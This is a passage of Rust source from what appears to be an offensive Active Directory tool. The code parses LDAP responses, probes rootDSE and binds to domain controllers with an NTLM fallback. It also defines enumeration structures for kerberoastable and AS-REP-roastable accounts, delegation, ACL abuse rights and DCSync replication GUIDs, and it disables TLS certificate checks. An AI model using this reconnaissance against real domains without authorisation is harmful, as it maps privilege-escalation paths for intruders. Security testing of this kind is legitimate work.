    let _ = ber_read_tlv(&rest, &mut inner); // skip messageID
    if let Some((op_tag, op_data)) = ber_read_tlv(&rest, &mut inner) {
        match op_tag {
            0x64 => LdapMsgKind::SearchEntry, // SearchResultEntry [APPLICATION 4]
            0x65 => {
                // SearchResultDone [APPLICATION 5]
                let mut oi = 0usize;
                if let Some((0x0A, rc_data)) = ber_read_tlv(&op_data, &mut oi) {
                    let rc = rc_data.first().copied().unwrap_or(80);
                    LdapMsgKind::SearchDone(rc)
                } else {
                    LdapMsgKind::SearchDone(80)
                }
            }
            0x73 => {
                // SearchResultReference [APPLICATION 19] -- SEQUENCE OF URI
                let mut uris = Vec::new();
                let mut oi = 0usize;
                while let Some((_, uri_data)) = ber_read_tlv(&op_data, &mut oi) {
                    if let Ok(s) = String::from_utf8(uri_data.to_vec()) {
                        uris.push(s);
                    }
                }
                LdapMsgKind::SearchReferral(uris)
            }
            _ => LdapMsgKind::Other,
        }
    } else {
        LdapMsgKind::Other
    }
}

/// Parse a SearchResultEntry [APPLICATION 4] into an ldap3::SearchEntry.
fn parse_search_result_entry(msg: &[u8]) -> Option<ldap3::SearchEntry> {
    use std::collections::HashMap;

    let mut off = 0usize;
    let (_, seq_data) = ber_read_tlv(msg, &mut off)?; // SEQUENCE

    let mut inner = 0usize;
    ber_read_tlv(&seq_data, &mut inner)?; // skip messageID

    let (op_tag, op_data) = ber_read_tlv(&seq_data, &mut inner)?;
    if op_tag != 0x64 {
        return None;
    } // [APPLICATION 4]

    let mut entry_off = 0usize;
    let (_, dn_data) = ber_read_tlv(&op_data, &mut entry_off)?; // objectName OCTET STRING
    let dn = String::from_utf8_lossy(&dn_data).into_owned();

    let (_, attrs_data) = ber_read_tlv(&op_data, &mut entry_off)?; // attributes SEQUENCE OF

    let mut attrs: std::collections::HashMap<String, Vec<String>> = HashMap::new();
    let mut bin_attrs: std::collections::HashMap<String, Vec<Vec<u8>>> = HashMap::new();
    let mut attr_off = 0usize;

    while attr_off < attrs_data.len() {
        let (_, seq_inner) = match ber_read_tlv(&attrs_data, &mut attr_off) {
            Some(v) => v,
            None => break,
        };

        let mut pair_off = 0usize;
        let (_, type_data) = match ber_read_tlv(&seq_inner, &mut pair_off) {
            Some(v) => v,
            None => continue,
        };
        let attr_name = String::from_utf8_lossy(&type_data).into_owned();

        let (_, set_data) = match ber_read_tlv(&seq_inner, &mut pair_off) {
            Some(v) => v,
            None => continue,
        };

        let mut str_vals: Vec<String> = Vec::new();
        let mut bin_vals: Vec<Vec<u8>> = Vec::new();
        let mut val_off = 0usize;
        while val_off < set_data.len() {
            let (_, val_data) = match ber_read_tlv(&set_data, &mut val_off) {
                Some(v) => v,
                None => break,
            };
            match String::from_utf8(val_data.clone()) {
                Ok(s) => str_vals.push(s),
                Err(_) => {
                    // Binary value -- store in bin_attrs and a hex string in attrs
                    str_vals.push(hex::encode(&val_data));
                    bin_vals.push(val_data);
                }
            }
        }

        attrs.insert(attr_name.clone(), str_vals);
        if !bin_vals.is_empty() {
            bin_attrs.insert(attr_name, bin_vals);
        }
    }

    Some(ldap3::SearchEntry {
        dn,
        attrs,
        bin_attrs,
    })
}

/// Parse `resultCode`, `matchedDN` and `diagnosticMessage` from a BindResponse.
///
/// The diagnostic message is where a Windows DC explains *why* it refused a
/// bind (e.g. "The server requires binds to turn on integrity checking if
/// SSL/TLS are not already active on the connection"), so it is worth
/// surfacing verbatim in errors.
fn parse_bind_response_result(msg: &[u8]) -> (u8, String, String) {
    let mut off = 0usize;
    if let Some((_, seq_data)) = ber_read_tlv(msg, &mut off) {
        let mut inner = 0usize;
        ber_read_tlv(&seq_data, &mut inner); // skip messageID
        if let Some((_, op_data)) = ber_read_tlv(&seq_data, &mut inner) {
            let mut oi = 0usize;
            let rc = match ber_read_tlv(&op_data, &mut oi) {
                Some((0x0A, rc_data)) => rc_data.first().copied().unwrap_or(80),
                _ => 80,
            };
            let matched_dn = match ber_read_tlv(&op_data, &mut oi) {
                Some((0x04, dn)) => String::from_utf8_lossy(&dn).into_owned(),
                _ => String::new(),
            };
            let diag = match ber_read_tlv(&op_data, &mut oi) {
                Some((0x04, d)) => String::from_utf8_lossy(&d).into_owned(),
                _ => String::new(),
            };
            return (rc, matched_dn, diag);
        }
    }
    (80, String::new(), String::new())
}

/// Parse SASL server credentials from a BindResponse (rc=14 = saslBindInProgress).
fn parse_bind_response_sasl(msg: &[u8]) -> std::result::Result<Vec<u8>, String> {
    let mut off = 0usize;
    let (_, seq_data) = ber_read_tlv(msg, &mut off).ok_or("No outer sequence")?;
    let mut inner = 0usize;
    ber_read_tlv(&seq_data, &mut inner); // skip messageID
    let (_, op_data) = ber_read_tlv(&seq_data, &mut inner).ok_or("No protocolOp")?;
    let mut oi = 0usize;
    let (rc_tag, rc_data) = ber_read_tlv(&op_data, &mut oi).ok_or("No resultCode")?;
    if rc_tag != 0x0A {
        return Err(format!("Expected ENUMERATED, got 0x{rc_tag:02X}"));
    }
    let rc = rc_data.first().copied().unwrap_or(80);
    if rc != 14 && rc != 0 {
        return Err(format!("BindResponse rc={rc}"));
    }
    // Skip matchedDN and diagnosticMessage
    ber_read_tlv(&op_data, &mut oi); // matchedDN
    ber_read_tlv(&op_data, &mut oi); // diagnosticMessage
    // serverSaslCreds = [7] IMPLICIT OCTET STRING
    if let Some((tag, creds)) = ber_read_tlv(&op_data, &mut oi)
        && (tag == 0x87 || tag == 0x04)
    {
        return Ok(creds);
    }
    Err("No SASL credentials in BindResponse".to_string())
}

/// BER TLV reader: returns (tag, value) and advances `offset`.
fn ber_read_tlv(data: &[u8], offset: &mut usize) -> Option<(u8, Vec<u8>)> {
    if *offset >= data.len() {
        return None;
    }
    let tag = data[*offset];
    *offset += 1;

    if *offset >= data.len() {
        return None;
    }
    let first_len = data[*offset];
    *offset += 1;

    let length = if first_len < 0x80 {
        first_len as usize
    } else {
        let extra = (first_len & 0x7F) as usize;
        if extra == 0 || extra > 4 || *offset + extra > data.len() {
            return None;
        }
        let mut l = 0usize;
        for i in 0..extra {
            l = (l << 8) | (data[*offset + i] as usize);
        }
        *offset += extra;
        l
    };

    if *offset + length > data.len() {
        return None;
    }
    let value = data[*offset..*offset + length].to_vec();
    *offset += length;
    Some((tag, value))
}

/// Parsed AD user object
#[derive(Debug, Clone)]
pub struct AdUser {
    /// Object or account name.
    pub sam_account_name: String,
    /// Object or account name.
    pub distinguished_name: String,
    /// Object or account name.
    pub user_principal_name: Option<String>,
    /// Item count
    pub user_account_control: u32,
    /// member of field
    pub member_of: Vec<String>,
    /// Object or account name.
    pub service_principal_names: Vec<String>,
    /// Item count
    pub admin_count: bool,
    /// pwd last set field
    pub pwd_last_set: Option<String>,
    /// last logon field
    pub last_logon: Option<String>,
    /// description field
    pub description: Option<String>,
    /// allowed to delegate to field
    pub allowed_to_delegate_to: Vec<String>,
    /// enabled field
    pub enabled: bool,
    /// dont req preauth field
    pub dont_req_preauth: bool,
    /// trusted for delegation field
    pub trusted_for_delegation: bool,
    /// constrained delegation field
    pub constrained_delegation: bool,
}

/// Parsed AD computer object
#[derive(Debug, Clone)]
pub struct AdComputer {
    /// Object or account name.
    pub sam_account_name: String,
    /// Object or account name.
    pub distinguished_name: String,
    /// Object or account name.
    pub dns_hostname: Option<String>,
    /// operating system field
    pub operating_system: Option<String>,
    /// os version field
    pub os_version: Option<String>,
    /// Item count
    pub user_account_control: u32,
    /// Object or account name.
    pub service_principal_names: Vec<String>,
    /// allowed to delegate to field
    pub allowed_to_delegate_to: Vec<String>,
    /// last logon field
    pub last_logon: Option<String>,
    /// unconstrained delegation field
    pub unconstrained_delegation: bool,
    /// constrained delegation field
    pub constrained_delegation: bool,
}

/// Parsed AD group object
#[derive(Debug, Clone)]
pub struct AdGroup {
    /// Object or account name.
    pub sam_account_name: String,
    /// Object or account name.
    pub distinguished_name: String,
    /// members field
    pub members: Vec<String>,
    /// member of field
    pub member_of: Vec<String>,
    /// description field
    pub description: Option<String>,
    /// Item count
    pub admin_count: bool,
    /// Classification for this object.
    pub group_type: i32,
}

/// Parsed AD domain trust
#[derive(Debug, Clone)]
pub struct AdTrust {
    /// trust partner field
    pub trust_partner: String,
    /// trust direction field
    pub trust_direction: TrustDirection,
    /// Classification for this object.
    pub trust_type: TrustType,
    /// trust attributes field
    pub trust_attributes: u32,
    /// Object or account name.
    pub flat_name: Option<String>,
}

#[derive(Debug, Clone, PartialEq)]
pub enum TrustDirection {
    /// `Disabled` variant
    Disabled,
    /// `Inbound` variant
    Inbound,
    /// `Outbound` variant
    Outbound,
    /// `Bidirectional` variant
    Bidirectional,
    /// `Unknown` variant
    Unknown(u32),
}

impl TrustDirection {
    fn from_raw(val: u32) -> Self {
        match val {
            0 => Self::Disabled,
            1 => Self::Inbound,
            2 => Self::Outbound,
            3 => Self::Bidirectional,
            other => Self::Unknown(other),
        }
    }
}

impl std::fmt::Display for TrustDirection {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Disabled => write!(f, "Disabled"),
            Self::Inbound => write!(f, "Inbound"),
            Self::Outbound => write!(f, "Outbound"),
            Self::Bidirectional => write!(f, "Bidirectional"),
            Self::Unknown(v) => write!(f, "Unknown({v})"),
        }
    }
}

#[derive(Debug, Clone, PartialEq)]
pub enum TrustType {
    /// `Downlevel` variant
    Downlevel,
    /// `Uplevel` variant
    Uplevel,
    /// `Mit` variant
    Mit,
    /// `Dce` variant
    Dce,
    /// `Unknown` variant
    Unknown(u32),
}

impl TrustType {
    fn from_raw(val: u32) -> Self {
        match val {
            1 => Self::Downlevel,
            2 => Self::Uplevel,
            3 => Self::Mit,
            4 => Self::Dce,
            other => Self::Unknown(other),
        }
    }
}

impl std::fmt::Display for TrustType {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Downlevel => write!(f, "Downlevel (Windows NT)"),
            Self::Uplevel => write!(f, "Uplevel (Windows 2000+)"),
            Self::Mit => write!(f, "MIT (non-Windows Kerberos)"),
            Self::Dce => write!(f, "DCE"),
            Self::Unknown(v) => write!(f, "Unknown({v})"),
        }
    }
}

/// Summary of domain enumeration results
#[derive(Debug, Clone)]
pub struct DomainEnumeration {
    /// Domain FQDN
    pub domain: String,
    /// base dn field
    pub base_dn: String,
    /// users field
    pub users: Vec<AdUser>,
    /// computers field
    pub computers: Vec<AdComputer>,
    /// groups field
    pub groups: Vec<AdGroup>,
    /// trusts field
    pub trusts: Vec<AdTrust>,
    /// kerberoastable field
    pub kerberoastable: Vec<AdUser>,
    /// asrep roastable field
    pub asrep_roastable: Vec<AdUser>,
    /// unconstrained delegation field
    pub unconstrained_delegation: Vec<AdComputer>,
    /// constrained delegation users field
    pub constrained_delegation_users: Vec<AdUser>,
    /// constrained delegation computers field
    pub constrained_delegation_computers: Vec<AdComputer>,
    /// Domain FQDN
    pub domain_admins: Vec<String>,
    /// Service Principal Name
    pub spn_map: HashMap<String, Vec<String>>,
    /// gpos field
    pub gpos: Vec<GpoInfo>,
    /// acl entries field
    pub acl_entries: Vec<DaclInfo>,
    /// SID -> SAM account name mapping (built during enumeration)
    pub sid_to_name: HashMap<String, String>,
}

// -----------------------------------------------------
//  ACL / DACL Types
// -----------------------------------------------------

/// ACE type from an Active Directory DACL
#[derive(Debug, Clone, PartialEq)]
pub enum AceType {
    /// `AccessAllowed` variant
    AccessAllowed,
    /// `AccessDenied` variant
    AccessDenied,
    /// `AccessAllowedObject` variant
    AccessAllowedObject,
    /// `AccessDeniedObject` variant
    AccessDeniedObject,
    /// `Unknown` variant
    Unknown(u8),
}

impl AceType {
    fn from_raw(val: u8) -> Self {
        match val {
            0x00 => Self::AccessAllowed,
            0x01 => Self::AccessDenied,
            0x05 => Self::AccessAllowedObject,
            0x06 => Self::AccessDeniedObject,
            other => Self::Unknown(other),
        }
    }
}

impl std::fmt::Display for AceType {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::AccessAllowed => write!(f, "ACCESS_ALLOWED"),
            Self::AccessDenied => write!(f, "ACCESS_DENIED"),
            Self::AccessAllowedObject => write!(f, "ACCESS_ALLOWED_OBJECT"),
            Self::AccessDeniedObject => write!(f, "ACCESS_DENIED_OBJECT"),
            Self::Unknown(v) => write!(f, "UNKNOWN(0x{v:02x})"),
        }
    }
}

/// A parsed Access Control Entry from an AD object's DACL
#[derive(Debug, Clone)]
pub struct AceEntry {
    /// Classification for this object.
    pub ace_type: AceType,
    /// ace flags field
    pub ace_flags: u8,
    /// access mask field
    pub access_mask: u32,
    /// Security Identifier
    pub trustee_sid: String,
    /// Object type GUID (for object-specific ACEs)
    pub object_type: Option<String>,
    /// Inherited object type GUID
    pub inherited_object_type: Option<String>,
}

impl AceEntry {
    /// Check if this ACE grants GenericAll
    pub fn is_generic_all(&self) -> bool {
        self.access_mask & 0x10000000 != 0 || self.access_mask == 0x000F01FF
    }

    /// Check if this ACE grants WriteDacl
    pub fn is_write_dacl(&self) -> bool {
        self.access_mask & 0x00040000 != 0
    }

    /// Check if this ACE grants WriteOwner
    pub fn is_write_owner(&self) -> bool {
        self.access_mask & 0x00080000 != 0
    }

    /// Check if this ACE grants GenericWrite
    pub fn is_generic_write(&self) -> bool {
        self.access_mask & 0x40000000 != 0
    }

    /// Check if this ACE grants extended right (DS-Control-Access)
    pub fn is_extended_right(&self) -> bool {
        self.access_mask & 0x00000100 != 0
    }

    /// Check if this ACE grants WriteProperty
    pub fn is_write_prop(&self) -> bool {
        self.access_mask & 0x00000020 != 0
    }
}

/// DACL information for an AD object
#[derive(Debug, Clone)]
pub struct DaclInfo {
    /// object dn field
    pub object_dn: String,
    /// Security Identifier
    pub owner_sid: String,
    /// aces field
    pub aces: Vec<AceEntry>,
}

/// Group Policy Object information
#[derive(Debug, Clone)]
pub struct GpoInfo {
    /// Object or account name.
    pub display_name: String,
    /// cn field
    pub cn: String,
    /// Filesystem path.
    pub gpc_file_sys_path: String,
    /// Object or account name.
    pub distinguished_name: String,
    /// when changed field
    pub when_changed: Option<String>,
    /// flags field
    pub flags: u32,
}

/// Well-known AD control access right GUIDs
pub mod ad_rights {
    /// User-Force-Change-Password
    pub const FORCE_CHANGE_PASSWORD: &str = "00299570-246d-11d0-a768-00aa006e0529";
    /// DS-Replication-Get-Changes
    pub const REPL_GET_CHANGES: &str = "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2";
    /// DS-Replication-Get-Changes-All
    pub const REPL_GET_CHANGES_ALL: &str = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2";
    /// DS-Replication-Get-Changes-In-Filtered-Set
    pub const REPL_GET_CHANGES_FILTERED: &str = "89e95b76-444d-4c62-991a-0facbeda640c";
    /// Write-Member (add/remove group members)
    pub const WRITE_MEMBER: &str = "bf9679c0-0de6-11d0-a285-00aa003049e2";
    /// Self-Membership (add self to group)
    pub const SELF_MEMBERSHIP: &str = "bf9679c0-0de6-11d0-a285-00aa003049e2";
}

/// Trust attribute flags (MS-ADTS section 6.1.6.7.9)
pub mod trust_flags {
    pub const NON_TRANSITIVE: u32 = 0x00000001;
    pub const UPLEVEL_ONLY: u32 = 0x00000002;
    pub const QUARANTINED_DOMAIN: u32 = 0x00000004;
    pub const FOREST_TRANSITIVE: u32 = 0x00000008;
    pub const CROSS_ORGANIZATION: u32 = 0x00000010;
    pub const WITHIN_FOREST: u32 = 0x00000020;
    pub const TREAT_AS_EXTERNAL: u32 = 0x00000040;
    pub const USES_RC4_ENCRYPTION: u32 = 0x00000080;
    pub const USES_AES_KEYS: u32 = 0x00000100;
    pub const PIM_TRUST: u32 = 0x00000400;

    /// Parse trust attributes into human-readable flags
    pub fn describe(attrs: u32) -> Vec<&'static str> {
        let mut flags = Vec::new();
        if attrs & NON_TRANSITIVE != 0 {
            flags.push("NON_TRANSITIVE");
        }
        if attrs & UPLEVEL_ONLY != 0 {
            flags.push("UPLEVEL_ONLY");
        }
        if attrs & QUARANTINED_DOMAIN != 0 {
            flags.push("QUARANTINED");
        }
        if attrs & FOREST_TRANSITIVE != 0 {
            flags.push("FOREST_TRANSITIVE");
        }
        if attrs & CROSS_ORGANIZATION != 0 {
            flags.push("CROSS_ORG");
        }
        if attrs & WITHIN_FOREST != 0 {
            flags.push("WITHIN_FOREST");
        }
        if attrs & TREAT_AS_EXTERNAL != 0 {
            flags.push("TREAT_AS_EXTERNAL");
        }
        if attrs & USES_RC4_ENCRYPTION != 0 {
            flags.push("RC4");
        }
        if attrs & USES_AES_KEYS != 0 {
            flags.push("AES");
        }
        if attrs & PIM_TRUST != 0 {
            flags.push("PIM");
        }
        if flags.is_empty() {
            flags.push("NONE");
        }
        flags
    }
}

// ===========================================================
//  Connection & Authentication
// ===========================================================

/// RootDSE information obtained without any bind (pre-auth discovery).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RootDseInfo {
    /// DNS domain name from rootDSE
    pub dns_domain_name: Option<String>,
    /// DNS host name from rootDSE
    pub dns_host_name: Option<String>,
    /// Default naming context
    pub default_naming_context: Option<String>,
    /// All naming contexts
    pub naming_contexts: Vec<String>,
    /// Supported SASL mechanisms
    pub supported_sasl_mechanisms: Vec<String>,
    /// Supported LDAP versions
    pub supported_ldap_versions: Vec<String>,
    /// Server name
    pub server_name: Option<String>,
    /// Domain controller functionality level
    pub domain_functionality: Option<String>,
    /// Forest functionality level
    pub forest_functionality: Option<String>,
    /// Is the DC a global catalog
    pub is_global_catalog_ready: Option<bool>,
}

/// Probe rootDSE without performing any LDAP bind.
/// Works even when anonymous/simple binds are disabled (Windows 2025).
/// This is the "LDAP ping" technique used by traditional tools.
pub async fn probe_rootdse_raw(dc_ip: &str, use_tls: bool) -> Result<RootDseInfo> {
    use tokio::io::AsyncWriteExt;

    let port = if use_tls { LDAPS_PORT } else { LDAP_PORT };
    info!("Probing rootDSE on {dc_ip}:{port} (no bind)");

    let mut stream = tokio::net::TcpStream::connect(format!("{dc_ip}:{port}"))
        .await
        .map_err(|e| OverthroneError::Ldap {
            target: dc_ip.to_string(),
            reason: format!("TCP connect failed: {e}"),
        })?;

    // Build LDAP SearchRequest for rootDSE:
    //   base = "" (empty), scope = base (0), filter = (objectClass=*)
    let mut msg = Vec::new();

    // Message ID = 1
    msg.extend_from_slice(&ber_integer(1));

    // SearchRequest [APPLICATION 3]
    let mut search = Vec::new();
    search.extend_from_slice(&ber_octet_string(b"")); // base DN = ""
    search.extend_from_slice(&ber_enumerated(0)); // scope = base
    search.extend_from_slice(&ber_enumerated(0)); // deref = never
    search.extend_from_slice(&ber_integer(0)); // sizeLimit = unlimited
    search.extend_from_slice(&ber_integer(10)); // timeLimit = 10s
    search.extend_from_slice(&ber_boolean(false)); // typesOnly = FALSE

    // Filter: (objectClass=*)
    let mut filter_data = Vec::new();
    filter_data.extend_from_slice(&ber_octet_string(b"objectClass"));
    filter_data.extend_from_slice(&ber_octet_string(b"*"));
    let filter = ber_tlv(0xA3, &filter_data); // equality filter [APPLICATION 3]
    search.extend_from_slice(&filter);

    // Attributes to request
    let attrs = [
        "dnsHostName",
        "defaultNamingContext",
        "namingContexts",
        "supportedSASLMechanisms",
        "supportedLDAPVersion",
        "serverName",
        "domainFunctionality",
        "forestFunctionality",
        "isGlobalCatalogReady",
    ];
    let mut attr_seq = Vec::new();
    for a in &attrs {
        attr_seq.extend_from_slice(&ber_octet_string(a.as_bytes()));
    }
    search.extend_from_slice(&ber_sequence(&attr_seq));

    let search_req = ber_tlv(0x63, &search); // [APPLICATION 3]
    msg.extend_from_slice(&search_req);
    let ldap_msg = ber_sequence(&msg);

    stream
        .write_all(&ldap_msg)
        .await
        .map_err(|e| OverthroneError::Ldap {
            target: dc_ip.to_string(),
            reason: format!("Send rootDSE probe failed: {e}"),
        })?;

    // Parse response
    let mut info = RootDseInfo {
        dns_domain_name: None,
        dns_host_name: None,
        default_naming_context: None,
        naming_contexts: Vec::new(),
        supported_sasl_mechanisms: Vec::new(),
        supported_ldap_versions: Vec::new(),
        server_name: None,
        domain_functionality: None,
        forest_functionality: None,
        is_global_catalog_ready: None,
    };

    // Read and parse LDAP response messages
    let mut response_buf = Vec::new();
    let mut done = false;
    while !done {
        let Ok(msg_bytes) = raw_ldap_recv_from_buf(&mut stream, &mut response_buf).await else {
            break;
        };
        // Parse the message
        let mut off = 0usize;
        if let Some((_, seq_data)) = ber_read_tlv(&msg_bytes, &mut off) {
            let mut inner = 0usize;
            // Skip messageID
            let _ = ber_read_tlv(&seq_data, &mut inner);
            // Get protocolOp
            if let Some((op_tag, op_data)) = ber_read_tlv(&seq_data, &mut inner) {
                match op_tag {
                    0x64 => {
                        // SearchResultEntry -- parse attributes
                        let mut entry_off = 0usize;
                        let _ = ber_read_tlv(&op_data, &mut entry_off); // DN
                        if let Some((_, attrs_data)) = ber_read_tlv(&op_data, &mut entry_off) {
                            parse_rootdse_attrs(&attrs_data, &mut info);
                        }
                    }
                    0x65 => {
                        // SearchResultDone -- check resultCode
                        let mut oi = 0usize;
                        if let Some((0x0A, rc_data)) = ber_read_tlv(&op_data, &mut oi) {
                            let rc = rc_data.first().copied().unwrap_or(80);
                            if rc != 0 && rc != 4 {
                                // rc=4 is sizeLimitExceeded (partial results OK)
                                debug!("rootDSE probe done with rc={rc}");
                            }
                        }
                        done = true;
                    }
                    _ => {
                        // Other message, keep reading
                    }
                }
            }
        }
    }

    info!(
        "rootDSE probe complete: domain={:?}, sasl_mechs={:?}",
        info.dns_domain_name, info.supported_sasl_mechanisms
    );

    Ok(info)
}

/// Read a single LDAP message from stream, accumulating into buffer.
async fn raw_ldap_recv_from_buf(
    stream: &mut tokio::net::TcpStream,
    buf: &mut Vec<u8>,
) -> std::result::Result<Vec<u8>, String> {
    use tokio::io::AsyncReadExt;

    // Read tag
    if buf.is_empty() {
        let mut tag_buf = [0u8; 1];
        stream
            .read_exact(&mut tag_buf)
            .await
            .map_err(|e| format!("LDAP BER read tag byte failed: {e}"))?;
        buf.push(tag_buf[0]);
    }

    // Read length
    if buf.len() < 2 {
        let mut len_first = [0u8; 1];
        stream
            .read_exact(&mut len_first)
            .await
            .map_err(|e| format!("LDAP BER read length byte failed: {e}"))?;
        buf.push(len_first[0]);

        let extra = if len_first[0] < 0x80 {
            0
        } else {
            (len_first[0] & 0x7F) as usize
        };
        for _ in 0..extra {
            let mut b = [0u8; 1];
            stream
                .read_exact(&mut b)
                .await
                .map_err(|e| format!("LDAP BER read extended length byte failed: {e}"))?;
            buf.push(b[0]);
        }
    }

    // Calculate expected total length
    let total_len = if buf.len() >= 2 {
        let first_len = buf[1];
        if first_len < 0x80 {
            2 + first_len as usize
        } else {
            let extra = (first_len & 0x7F) as usize;
            let mut l: usize = 0;
            for i in 0..extra {
                l = (l << 8) | (buf[2 + i] as usize);
            }
            2 + extra + l
        }
    } else {
        return Err(format!(
            "LDAP BER incomplete header: expected at least 2 bytes, got {}",
            buf.len()
        ));
    };

    // Read remaining data
    while buf.len() < total_len {
        let mut chunk = vec![0u8; total_len - buf.len()];
        let n = stream
            .read(&mut chunk)
            .await
            .map_err(|e| format!("LDAP BER read payload failed: {e}"))?;
        if n == 0 {
            return Err(format!(
                "LDAP BER connection closed: expected {} bytes, got {}/{}",
                total_len - buf.len(),
                buf.len(),
                total_len
            ));
        }
        buf.extend_from_slice(&chunk[..n]);
    }

    let msg = buf.clone();
    buf.clear();
    Ok(msg)
}

/// Parse rootDSE attributes from BER-encoded data.
fn parse_rootdse_attrs(data: &[u8], info: &mut RootDseInfo) {
    let mut off = 0usize;
    while off < data.len() {
        if let Some((_, seq_inner)) = ber_read_tlv(data, &mut off) {
            let mut pair_off = 0usize;
            if let Some((_, type_data)) = ber_read_tlv(&seq_inner, &mut pair_off) {
                let attr_name = String::from_utf8_lossy(&type_data);
                if let Some((_, set_data)) = ber_read_tlv(&seq_inner, &mut pair_off) {
                    let mut val_off = 0usize;
                    while val_off < set_data.len() {
                        if let Some((_, val_data)) = ber_read_tlv(&set_data, &mut val_off) {
                            let val = String::from_utf8_lossy(&val_data);
                            match attr_name.as_ref() {
                                "dnsHostName" => info.dns_host_name = Some(val.into_owned()),
                                "defaultNamingContext" => {
                                    info.default_naming_context = Some(val.into_owned())
                                }
                                "namingContexts" => info.naming_contexts.push(val.into_owned()),
                                "supportedSASLMechanisms" => {
                                    info.supported_sasl_mechanisms.push(val.into_owned())
                                }
                                "supportedLDAPVersion" => {
                                    info.supported_ldap_versions.push(val.into_owned())
                                }
                                "serverName" => info.server_name = Some(val.into_owned()),
                                "domainFunctionality" => {
                                    info.domain_functionality = Some(val.into_owned())
                                }
                                "forestFunctionality" => {
                                    info.forest_functionality = Some(val.into_owned())
                                }
                                "isGlobalCatalogReady" => {
                                    info.is_global_catalog_ready =
                                        Some(val.eq_ignore_ascii_case("TRUE"));
                                }
                                _ => {}
                            }
                        }
                    }
                }
            }
        }
    }
}

impl LdapSession {
    /// Connect and bind to an LDAP server using simple authentication.
    /// Automatically falls back to SASL NTLM bind if simple bind is rejected
    /// (e.g., Windows Server 2025 with LDAP signing required).
    /// `domain` should be like "corp.local", `username` like "admin" or "CORP\\admin".
    pub async fn connect(
        dc_ip: &str,
        domain: &str,
        username: &str,
        password: &str,
        use_tls: bool,
    ) -> Result<Self> {
        let port = if use_tls { LDAPS_PORT } else { LDAP_PORT };
        let scheme = if use_tls { "ldaps" } else { "ldap" };
        let url = format!("{scheme}://{dc_ip}:{port}");

        info!("Connecting to LDAP: {url}");

        let settings = LdapConnSettings::new()
            .set_conn_timeout(Duration::from_secs(30))
            .set_no_tls_verify(true);

        let (conn, mut ldap) = LdapConnAsync::with_settings(settings, &url)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: url.clone(),
                reason: format!("Connection failed: {e}"),
            })?;

        spawn_ldap_driver(conn);

        // Build bind DN: use UPN (user@domain) format for Kerberos compatibility.
        // DOMAIN\user (NTLM) format breaks Kerberos LDAP bind; UPN works for both.
        let bind_dn = if username.contains('\\') || username.contains('@') {
            username.to_string()
        } else {
            format!("{username}@{domain}")
        };

        info!("LDAP bind as: {bind_dn}");

        let result = ldap.simple_bind(&bind_dn, password).await;

        match result {
            Ok(res) if res.rc == 0 => {
                let base_dn = domain_to_base_dn(domain);
                info!(
                    "LDAP bind successful ({}). Base DN: {base_dn}",
                    BindType::Authenticated
                );
                let mut session = LdapSession {
                    ldap: Some(ldap),
                    raw: None,
                    base_dn,
                    domain: domain.to_string(),
                    dc_ip: dc_ip.to_string(),
                    bind_type: BindType::Authenticated,
                };
                session.refresh_base_dn_from_rootdse().await;
                Ok(session)
            }
            Ok(res) => {
                let rc = res.rc;
                let reason = ldap_rc_to_string(rc);
                warn!("LDAP simple bind rejected (rc={rc}): {reason}");

                if rc == 8 || rc == 49 {
                    info!(
                        "Attempting SASL NTLM bind fallback (rc={rc}: {})",
                        if rc == 8 {
                            "strong auth required"
                        } else {
                            "invalid credentials — may need NTLM"
                        }
                    );
                    drop(ldap);
                    Self::connect_with_sasl_ntlm(dc_ip, domain, username, password, use_tls).await
                } else {
                    let auth_err = format!("Bind rejected (rc={rc}): {reason}");
                    Err(OverthroneError::Ldap {
                        target: dc_ip.to_string(),
                        reason: auth_err,
                    })
                }
            }
            Err(e) => {
                let err_str = e.to_string();
                if err_str.contains("Strong")
                    || err_str.contains("strong auth")
                    || err_str.contains("rc=8")
                {
                    info!("Simple bind failed with strong auth requirement, trying SASL NTLM");
                    drop(ldap);
                    Self::connect_with_sasl_ntlm(dc_ip, domain, username, password, use_tls).await
                } else {
                    Err(OverthroneError::Ldap {
                        target: dc_ip.to_string(),
                        reason: format!("Bind failed: {e}"),
                    })
                }
            }
        }
    }

    /// Connect using SASL NTLM bind via raw TCP.
    /// Used as fallback when simple bind is rejected (Windows 2025 LDAP signing).
    pub async fn connect_with_sasl_ntlm(
        dc_ip: &str,
        domain: &str,
        username: &str,
        password: &str,
        use_tls: bool,
    ) -> Result<Self> {
        // The raw backend speaks plain LDAP on 389 and relies on the NTLM SASL
        // security layer for integrity/confidentiality -- it has no TLS stack, so
        // asking for TLS here must not silently connect to 636 in cleartext.
        if use_tls {
            info!(
                "LDAP SASL NTLM backend has no TLS support; using port {LDAP_PORT} with \
                 NTLM signing+sealing instead of LDAPS"
            );
        }
        let addr = format!("{dc_ip}:{LDAP_PORT}");
        info!("Connecting to LDAP (SASL NTLM): {addr}");

        // Convert password to NT hash for raw NTLM bind
        let nt_hash = crate::proto::ntlm::nt_hash(password);

        let mut raw = RawLdapConn::connect(&addr).await?;
        raw.ntlm_bind(domain, username, &nt_hash).await?;

        let base_dn = domain_to_base_dn(domain);
        info!("SASL NTLM bind successful. Base DN: {base_dn}");
        let mut session = LdapSession {
            ldap: None,
            raw: Some(Box::new(raw)),
            base_dn,
            domain: domain.to_string(),
            dc_ip: dc_ip.to_string(),
            bind_type: BindType::Authenticated,
        };
        session.refresh_base_dn_from_rootdse().await;
        Ok(session)
    }

    /// Connect to the Global Catalog (port 3268/3269).
    /// GC holds a partial replica of all forest objects, avoiding cross-domain referrals.
    /// Supports password auth and simple bind.
    pub async fn connect_gc(
        dc_ip: &str,
        domain: &str,
        username: &str,
        password: &str,
        use_tls: bool,
    ) -> Result<Self> {
        let port = if use_tls { GC_LDAPS_PORT } else { GC_PORT };
        let scheme = if use_tls { "ldaps" } else { "ldap" };
        let url = format!("{scheme}://{dc_ip}:{port}");

        info!("Connecting to Global Catalog: {url}");

        let settings = LdapConnSettings::new()
            .set_conn_timeout(Duration::from_secs(30))
            .set_no_tls_verify(true);

        let (conn, mut ldap) = LdapConnAsync::with_settings(settings, &url)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: url.clone(),
